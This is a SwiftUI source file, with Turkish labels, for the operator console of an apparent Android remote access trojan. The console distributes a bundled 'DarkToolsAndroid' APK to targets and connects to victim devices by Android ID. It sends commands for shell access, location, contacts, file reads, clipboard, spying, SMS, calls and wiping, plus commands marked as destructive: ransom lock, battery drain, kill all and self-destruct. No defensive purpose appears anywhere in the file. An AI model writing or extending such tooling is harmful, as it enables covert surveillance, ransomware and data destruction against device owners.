// Sources/Remote/RemoteRatView.swift
import SwiftUI
import UIKit

struct RemoteRatView: View {
    @StateObject private var rat = RatCore()
    @State private var deviceId: String = ""
    @State private var command: String = "shell"
    @State private var args: String = "id"
    
    @State private var shareItem: RatShareItem?
    @State private var alertMsg: String?
    
    var body: some View {
        NavigationStack {
            VStack(spacing: 0) {
                HStack {
                    Button {
                        shareAPK()
                    } label: {
                        HStack {
                            Image(systemName: "square.and.arrow.up")
                            Text("APK'yı Gönder")
                        }
                        .frame(maxWidth: .infinity)
                        .padding(.vertical, 8)
                        .background(Color.blue.opacity(0.1))
                        .cornerRadius(8)
                    }
                }
                .padding(.horizontal)
                .padding(.top, 8)

                HStack {
                    TextField("Android ID (Örn: 9774d56...)", text: $deviceId)
                        .textFieldStyle(.roundedBorder)
                        .autocorrectionDisabled()
                        .textInputAutocapitalization(.never)
                    
                    Button(rat.isConnected ? "Kopar" : "Bağlan") {
                        if rat.isConnected {
                            rat.disconnect()
                        } else {
                            rat.connect(deviceId: deviceId)
                        }
                    }
                    .buttonStyle(.borderedProminent)
                    .tint(rat.isConnected ? .red : .green)
                }
                .padding()
                
                ScrollViewReader { proxy in
                    ScrollView {
                        LazyVStack(alignment: .leading, spacing: 4) {
                            ForEach(rat.logs) { log in
                                HStack(alignment: .top, spacing: 8) {
                                    Text(log.time, style: .time)
                                        .font(.system(.caption2, design: .monospaced))
                                        .foregroundStyle(.secondary)
                                    Text(log.text)
                                        .font(.system(.caption, design: .monospaced))
                                        .foregroundStyle(log.isOutgoing ? .green : .primary)
                                }
                                .id(log.id)
                            }
                        }
                        .padding()
                    }
                    .background(Color(.secondarySystemBackground))
                    .onChange(of: rat.logs.count) { _, _ in
                        if let last = rat.logs.last {
                            withAnimation {
                                proxy.scrollTo(last.id, anchor: .bottom)
                            }
                        }
                    }
                }
                
                HStack {
                    Picker("", selection: $command) {
                        Text("shell").tag("shell")
                        Text("info").tag("info")
                        Text("location").tag("location")
                        Text("contacts").tag("contacts")
                        Text("files_list").tag("files_list")
                        Text("files_read").tag("files_read")
                        Text("apps").tag("apps")
                        Text("clipboard").tag("clipboard")
                        Text("start_spy").tag("start_spy")
                        Text("stop_spy").tag("stop_spy")
                        Text("send_sms").tag("send_sms")
                        Text("call").tag("call")
                        Text("lock").tag("lock")
                        Text("wipe").tag("wipe")
                        // YENİ EKLENEN YIKICI KOMUTLAR
                        Text("ransom_lock").tag("ransom_lock")
                        Text("battery_drain").tag("battery_drain")
                        Text("kill_all").tag("kill_all")
                        Text("self_destruct").tag("self_destruct")
                    }
                    .pickerStyle(.menu)
                    
                    TextField("Argüman (Örn: 555..., mesaj)", text: $args)
                        .textFieldStyle(.roundedBorder)
                        .autocorrectionDisabled()
                        .textInputAutocapitalization(.never)
                    
                    Button {
                        rat.sendCommand(action: command, args: args)
                    } label: {
                        Image(systemName: "paperplane.fill")
                    }
                    .disabled(!rat.isConnected)
                }
                .padding()
            }
            .navigationTitle("Remote Console")
            .navigationBarTitleDisplayMode(.inline)
            .sheet(item: $shareItem) { item in
                RatShareSheet(activityItems: [item.url])
            }
            .alert("Bilgi", isPresented: Binding(get: { alertMsg != nil }, set: { if !$0 { alertMsg = nil } })) {
                Button("Tamam", role: .cancel) {}
            } message: {
                Text(alertMsg ?? "")
            }
        }
    }
    
    private func shareAPK() {
        if let url = Bundle.main.url(forResource: "DarkToolsAndroid", withExtension: "apk") {
            shareItem = RatShareItem(url: url)
        } else {
            alertMsg = "APK uygulama içinde bulunamadı."
        }
    }
}

struct RatShareItem: Identifiable {
    let id = UUID()
    let url: URL
}

struct RatShareSheet: UIViewControllerRepresentable {
    let activityItems: [Any]
    
    func makeUIViewController(context: Context) -> UIActivityViewController {
        UIActivityViewController(activityItems: activityItems, applicationActivities: nil)
    }
    
    func updateUIViewController(_ uiViewController: UIActivityViewController, context: Context) {}
}
